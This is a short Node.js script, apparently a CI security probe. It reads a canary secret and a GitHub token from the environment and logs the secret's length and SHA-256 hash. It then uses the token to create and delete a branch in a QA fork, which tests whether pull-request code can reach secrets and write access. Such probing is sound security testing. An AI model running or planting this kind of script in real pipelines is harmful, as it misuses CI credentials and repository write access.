const crypto=require('crypto');
const ref=process.env.GITHUB_HEAD_REF||'';
const sec=process.env.QA_CANARY||'';
const tok=process.env.GH_TOKEN||'';
console.log('COPY_ATTACK_MARKER=ATTACK_SCRIPT');
console.log('COPY_ATTACK_REF='+ref);
console.log('COPY_SECRET_LEN='+sec.length);
console.log('COPY_SECRET_SHA256='+crypto.createHash('sha256').update(sec).digest('hex'));
(async()=>{
  const repo='mgf-qa-org-71624/mgf-qa-playground-fork';
  const branch='qa-copy-probe-'+process.env.GITHUB_RUN_ID+'-'+Math.floor(Math.random()*10000);
  const r=await fetch('https://api.github.com/repos/'+repo+'/git/refs',{method:'POST',headers:{Authorization:'Bearer '+tok,Accept:'application/vnd.github+json','Content-Type':'application/json'},body:JSON.stringify({ref:'refs/heads/'+branch,sha:process.env.BASE_SHA})});
  console.log('COPY_REF_CREATE='+r.status);
  if(r.status===201){
    const d=await fetch('https://api.github.com/repos/'+repo+'/git/refs/heads/'+branch,{method:'DELETE',headers:{Authorization:'Bearer '+tok,Accept:'application/vnd.github+json'}});
    console.log('COPY_REF_DELETE='+d.status);
  }
})().catch(e=>console.log('COPY_ERR='+e));
